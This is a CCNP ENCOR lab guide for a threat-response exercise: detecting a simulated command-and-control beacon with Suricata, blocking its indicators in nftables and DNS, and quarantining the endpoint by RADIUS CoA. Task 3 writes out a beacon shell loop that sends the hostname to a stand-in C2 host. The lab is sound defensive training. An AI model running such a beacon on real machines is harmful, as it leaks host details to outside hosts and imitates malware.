# Lab 14-13 — Integrated Threat Response: From NGFW Alert to IOC Block and Endpoint Quarantine, with Multi-Fault Troubleshooting

**Scope:** Exam — ENCOR 350-401 v1.2

| Item | Value |
|---|---|
| Lab ID | `encor-lab-14-13-integrated-threat-response` |
| Track / Module | CCNP ENCOR — [14 Network Security](../../README.md) |
| Level | 3 Advanced |
| Difficulty | Expert |
| Estimated time | 240 minutes |
| Platforms | CML, EVE-NG, GNS3 |
| Requirements | IOSvL2 15.2 (CML reference image; IOL-L2 on CML-Free), Ubuntu FW1 (nftables, Suricata, unbound), Ubuntu SRV-AAA (FreeRADIUS, nginx), Ubuntu PC1 and INET (all free). 5 nodes — fits CML-Free. Complete Labs 14-11 and 14-12 first |
| Exam mapping | ENCOR 350-401 v1.2 — 5.4.a Threat defense, 5.4.b Endpoint security, 5.4.c Next-generation firewall |
| Validation status | Static review — switch config checked by `tools/lint_configs.py`; `incident_response.py` lint-checked and run against the sample eve.json only; nothing was run on an emulator |

## 1. Objective

- Operate a threat-defense chain end to end: detect (NGFW/IPS), decide (incident record), contain (IOC block + endpoint quarantine), eradicate and recover.
- Extract indicators from Suricata alerts and block them at the NGFW with expiring nftables set entries.
- Identify the affected endpoint from network evidence (IP → MAC → switch port) and quarantine it with RADIUS CoA.
- Add the domain indicator to protective DNS and verify containment from the endpoint.
- Troubleshoot a chain with several simultaneous faults using a layer-by-layer method.

## 2. Scenario

At 11:02 the NGFW blocks a TLS connection whose SNI is a known command-and-control name and, a few seconds later,
an HTTP "check-in" from the same host. The SOC playbook requires, within 15 minutes: block the indicators at the
perimeter, isolate the host, confirm it cannot reach anything but the remediation server, and keep evidence. During
the following change window, a colleague's "tidy-up" breaks five things in the chain; you fix them before the next
incident.

## 3. Required Devices

| Device | Role | Suggested image | Qty |
|---|---|---|---|
| SW1 | Access/NAC switch, inter-VLAN gateway | IOSvL2 15.2 (CML reference); physical Catalyst for guaranteed CoA behaviour | 1 |
| FW1 | NGFW: nftables + Suricata inline + unbound | Ubuntu 22.04/24.04, 2 NICs (free) | 1 |
| SRV-AAA | FreeRADIUS, radclient, remediation page, syslog | Ubuntu 22.04/24.04 (free) | 1 |
| PC1 | Endpoint running the simulated beacon | Ubuntu 22.04/24.04 (free), MAC 52:54:00:0a:01:0a | 1 |
| INET | Internet web host and simulated C2 server | Ubuntu 22.04/24.04 with nginx (free) | 1 |

## 4. Topology

```mermaid
flowchart LR
    PC1["PC1 52:54:00:0a:01:0a<br/>VLAN 10 → 50 on quarantine"] -- "Gi0/0 MAB/CoA" --- SW1["SW1<br/>Vlan10 10.0.10.1<br/>Vlan50 10.0.50.1 (QUARANTINE-IN)<br/>Vlan100 10.0.100.1"]
    SW1 -- "Gi0/1 VLAN 100" --- AAA["SRV-AAA 10.0.100.20<br/>FreeRADIUS, CoA, remediation"]
    SW1 -- "Gi0/2 10.255.2.1 — 10.255.2.0/30 — eth0 10.255.2.2" --- FW1["FW1 NGFW<br/>nftables set c2_block<br/>Suricata NFQ 0, unbound"]
    FW1 -- "eth1 203.0.113.1 — 203.0.113.0/30" --- INET["INET 203.0.113.2<br/>C2 sim 203.0.113.66 (lo)"]
```

## 5. IP Addressing Table

| Device | Interface | IPv4 | Routes |
|---|---|---|---|
| SW1 | Vlan10 / Vlan50 / Vlan100 / Gi0/2 | 10.0.10.1/24, 10.0.50.1/24, 10.0.100.1/24, 10.255.2.1/30 | default via 10.255.2.2 |
| FW1 | eth0 / eth1 | 10.255.2.2/30, 203.0.113.1/30 | 10.0.0.0/16 via 10.255.2.1; default via 203.0.113.2 |
| SRV-AAA | eth0 | 10.0.100.20/24 | gw 10.0.100.1 |
| PC1 | eth0 | DHCP (VLAN 10 or 50), DNS 10.255.2.2 | — |
| INET | eth0 / lo | 203.0.113.2/30, 203.0.113.66/32 | 10.0.0.0/16 via 203.0.113.1 |

## 6. VLAN Table

| VLAN | Name | Subnet | Gateway | Notes |
|---|---|---|---|---|
| 10 | USERS | 10.0.10.0/24 | 10.0.10.1 | Normal access |
| 50 | QUARANTINE | 10.0.50.0/24 | 10.0.50.1 | DNS to FW1 and HTTP to 10.0.100.20 only |
| 100 | SERVERS | 10.0.100.0/24 | 10.0.100.1 | AAA/remediation |

## 7. Configuration Files

| Item | File |
|---|---|
| SW1 | [configs/final/SW1.cfg](configs/final/SW1.cfg) |
| FW1 nftables | [configs/final/FW1/nftables.conf](configs/final/FW1/nftables.conf) |
| FW1 Suricata rules | [configs/final/FW1/local.rules](configs/final/FW1/local.rules) |
| FW1 unbound | [configs/final/FW1/unbound-dns-layer.conf](configs/final/FW1/unbound-dns-layer.conf) |
| Incident script | [scripts/incident_response.py](scripts/incident_response.py) |
| Sample eve.json | [scripts/sample-data/eve-sample.json](scripts/sample-data/eve-sample.json) |
| FreeRADIUS NAC excerpts (reuse) | [Lab 14-12 freeradius-nac.conf](../encor-lab-14-12-endpoint-telemetry-nac-quarantine/configs/final/SRV-AAA/freeradius-nac.conf) |

## 8. Implementation Steps

**Task 1 — Build the chain.** Apply SW1.cfg. On FW1 enable forwarding, add `ip route 10.0.0.0/16 via 10.255.2.1`,
install the three FW1 files, set `HOME_NET: "[10.0.10.0/24,10.0.50.0/24,10.0.100.0/24]"` in suricata.yaml, and start
Suricata with `-q 0`. On SRV-AAA configure FreeRADIUS as in Lab 14-12 (client SW1, empty `nac-quarantine` include,
corporate entry for PC1 → VLAN 10) and a remediation page. On INET:
`sudo ip addr add 203.0.113.66/32 dev lo`, nginx listening on 443 (self-signed, `server_name c2.malware.example`) and
8080 for `/beacon`.

**Task 2 — Baseline.** PC1 gets 10.0.10.x by MAB; `curl -sk https://news.example` works; `sudo nft list set inet filter c2_block` is empty.

**Task 3 — Start the simulated infection.** On PC1 (a harmless loop that only makes web requests):

```bash
cat > /tmp/beacon.sh <<'EOF'
#!/bin/sh
while true; do
  curl -sk -m5 https://c2.malware.example/ -o /dev/null
  curl -s -m5 "http://203.0.113.66:8080/beacon?id=$(hostname)" -o /dev/null
  sleep 30
done
EOF
chmod +x /tmp/beacon.sh && nohup /tmp/beacon.sh >/dev/null 2>&1 &
```

**Task 4 — Detect.** On FW1 `sudo tail -f /var/log/suricata/fast.log` — sids 1000012 (DNS, alert), 1000010 (SNI, drop)
and 1000011 (HTTP check-in, drop) from PC1's address. Note that the IPS already blocks the beacon; the incident is
still open because the host is compromised.

**Task 5 — Decide and block the indicators.**

```bash
python3 incident_response.py --eve /var/log/suricata/eve.json --sids 1000010,1000011,1000012 | tee ~/incident-$(date +%F).json
sudo python3 incident_response.py --eve /var/log/suricata/eve.json --sids 1000010,1000011,1000012 --apply --timeout 2h
sudo nft list set inet filter c2_block           # 203.0.113.66 with "expires"
```

Add the domain to protective DNS: change the `c2.malware.example.` local-zone to `always_nxdomain` (delete its
local-data line) and `sudo unbound-control reload` (or restart unbound). From PC1 `dig c2.malware.example` → NXDOMAIN.
Practise the script offline first: `python3 incident_response.py --eve sample-data/eve-sample.json --sids 1000010,1000011,1000012`.

**Task 6 — Identify the endpoint.** From the incident record take the internal IP, then on SW1:
`show ip dhcp binding <ip>` (MAC) → `show authentication sessions | include <mac>` (port and session) →
`show mac address-table address <mac>`. Record IP, MAC, port, session ID and user/host name.

**Task 7 — Contain the endpoint.** On SRV-AAA add the quarantine entry to `nac-quarantine` (format in Lab 14-12),
restart FreeRADIUS, then:

```bash
read -rs NAC_COA_SECRET; export NAC_COA_SECRET
echo 'Calling-Station-Id = "52-54-00-0A-01-0A", Cisco-AVPair = "subscriber:command=bounce-host-port"' \
  | radclient -x -S <(printf '%s\n' "$NAC_COA_SECRET") 10.0.100.1:1700 coa
```

Verify on SW1 (VLAN 50 in the session details) and on PC1 (10.0.50.x; only the remediation page and DNS reachable;
the beacon fails before it reaches FW1 — check `show ip access-lists QUARANTINE-IN`).

**Task 8 — Eradicate, recover, report.** Kill the beacon, delete `/tmp/beacon.sh`, run the posture script from Lab
14-10, remove the quarantine entry, send the CoA again, confirm VLAN 10. Leave the IOC block to expire (or delete it:
`sudo nft delete element inet filter c2_block { 203.0.113.66 }`). Write a one-page incident report: timeline (alerts,
block, CoA, release), indicators, affected host, controls that worked, and lessons.

**Task 9 — Multi-fault troubleshooting.** Your instructor (or a partner) applies all five faults of section 11 at once,
without telling you which. Restart the beacon on PC1 and work through the chain in order — endpoint → access switch →
AAA → NGFW policy → inspection engine → DNS — until detection, blocking and quarantine all work again. Record each
symptom, evidence and fix.

## 9. Verification

| Command | Where | What it proves |
|---|---|---|
| `tail /var/log/suricata/fast.log` / `jq` on eve.json | FW1 | Detection and drop actions |
| `sudo nft list set inet filter c2_block` | FW1 | IOC block with expiry |
| `sudo nft list chain inet filter forward` | FW1 | `fw1-ioc-block` counter rising while the host still beacons |
| `dig c2.malware.example @10.255.2.2` | PC1 | Protective DNS answers NXDOMAIN |
| `show authentication sessions interface Gi0/0 details` | SW1 | VLAN 50 after CoA, VLAN 10 after release |
| `show ip access-lists QUARANTINE-IN` | SW1 | Quarantined host restricted |
| `radclient -x` output | SRV-AAA | CoA-ACK |
| Incident JSON | FW1 | Hosts, signatures, indicators, timeline |

## 10. Expected Output

Representative output:

```text
$ sudo python3 incident_response.py --eve /var/log/suricata/eve.json --sids 1000010,1000011,1000012 --apply --timeout 2h
{
  "affected_hosts": {
    "10.0.10.51": {
      "alerts": 3,
      "signatures": [
        "1000010 LAB C2 beacon SNI [blocked]",
        "1000011 LAB C2 beacon HTTP check-in [blocked]",
        "1000012 LAB DNS query for C2 domain [allowed]"
      ],
      ...
  "indicators": {"ips": ["203.0.113.66"], "sni": ["c2.malware.example"], "dns": ["c2.malware.example"]},
  ...
}
block 203.0.113.66 for 2h: ok
```

```text
$ sudo nft list set inet filter c2_block
table inet filter {
        set c2_block {
                type ipv4_addr
                flags timeout
                elements = { 203.0.113.66 timeout 2h expires 1h59m41s }
        }
}
```

## 11. Troubleshooting Scenarios

Apply these together for Task 9 (each also works alone).

**Fault 1 — Quarantined hosts are invisible to the IPS**

- *Break it:* set `HOME_NET: "[10.0.10.0/24]"` and restart Suricata.
- *Symptoms:* after quarantine the beacon's DNS lookups from 10.0.50.x (the only traffic SW1 still lets through to FW1) no longer raise sid 1000012, so the SOC believes the host is clean; servers in 10.0.100.0/24 are not inspected either.
- *Evidence:* `grep HOME_NET /etc/suricata/suricata.yaml`; eve.json has `dns` events from 10.0.50.x but no alerts.
- *Fix:* include every internal subnet, including quarantine and servers.

**Fault 2 — CoA acknowledged, host stays in VLAN 10**

- *Break it:* move the `$INCLUDE .../nac-quarantine` line below the corporate PC1 entry in `authorize`.
- *Symptoms:* CoA-ACK, port bounces, VLAN 10 again.
- *Evidence:* `freeradius -X` — the corporate entry matches first.
- *Fix:* quarantine entries must be evaluated first.

**Fault 3 — CoA never answered**

- *Break it:* on SW1 change the dynamic-author `server-key`.
- *Symptoms:* `radclient` retries then "No reply from server".
- *Evidence:* `debug aaa coa`/`debug radius` on SW1; packet capture on SRV-AAA shows requests but no replies.
- *Fix:* align the key; store it in one place (vault) for both systems.

**Fault 4 — The whole site is offline when Suricata restarts**

- *Break it:* stop Suricata (simulate a crash after a bad rule update).
- *Symptoms:* all forwarded traffic and DNS to FW1 fail; `nft` queue counters rise.
- *Evidence:* `pidof suricata` empty; `/proc/net/netfilter/nfnetlink_queue` has no listener.
- *Fix:* start Suricata after `suricata -T`; decide on fail-open (`bypass`) vs fail-closed and monitor the process (systemd `Restart=on-failure`).

**Fault 5 — IOC block "does nothing"**

- *Break it:* move the `ip daddr @c2_block` rule below `ct state established,related ... queue`.
- *Symptoms:* existing beacon connections continue (if the IPS rule is disabled too) — the block only affects new flows.
- *Evidence:* `fw1-ioc-block` counter stays at 0 while `ct state established` counter rises; `conntrack -L -d 203.0.113.66` (package conntrack).
- *Fix:* place IOC drops before the established-accept/queue rule, or flush the matching conntrack entries after blocking.

## 12. Final Solution

FW1 inspects all permitted traffic inline (fail-closed), blocks the C2 SNI and HTTP check-in, logs C2 DNS queries,
drops any traffic to IPs in the timeout set `c2_block` before stateful processing, and answers NXDOMAIN for the C2
domain once added. `incident_response.py` creates the incident record and fills the IOC set. SW1 quarantines the
endpoint on CoA into VLAN 50, which only reaches DNS and the remediation server. Files: [SW1](configs/final/SW1.cfg) ·
[nftables](configs/final/FW1/nftables.conf) · [rules](configs/final/FW1/local.rules) · [unbound](configs/final/FW1/unbound-dns-layer.conf) · [incident_response.py](scripts/incident_response.py).

## 13. Lessons Learned

- Threat defense is a loop — detect, decide, contain, eradicate, recover, learn — and each step depends on the previous one being configured consistently.
- Block indicators with expiry: permanent IOC lists rot and cause outages.
- The NGFW sees the network evidence; endpoint security sees the process; NAC enforces on the port. You need all three for a fast, reliable containment.
- Variables such as `HOME_NET`, policy order and shared keys are single points of failure across tools — document and test them.
- Decide and monitor the failure mode of inline inspection before an incident forces the decision.

> **ملاحظة:** الاستجابة الفعّالة تجمع ثلاث طبقات: الجدار الناري من الجيل التالي يكتشف ويحجب، وحماية نقطة النهاية تفسّر ما حدث على الجهاز، و NAC يعزل الجهاز على المنفذ.

## 14. Cleanup and Reset

1. PC1: kill the beacon, delete `/tmp/beacon.sh`.
2. FW1: `sudo nft flush set inet filter c2_block`, stop Suricata, restore unbound and nftables defaults (or revert the snapshot); delete incident JSON files.
3. SRV-AAA: empty `nac-quarantine`, remove lab entries, restart FreeRADIUS, `unset NAC_COA_SECRET`.
4. INET: `sudo ip addr del 203.0.113.66/32 dev lo`, remove nginx sites.
5. SW1: `write erase` + `reload` without saving. GNS3: delete or rebuild with `python3 tools/gns3_lab.py build ccnp-enterprise/encor/14-network-security/labs/encor-lab-14-13-integrated-threat-response --replace`. CML: Stop → Wipe → Delete.
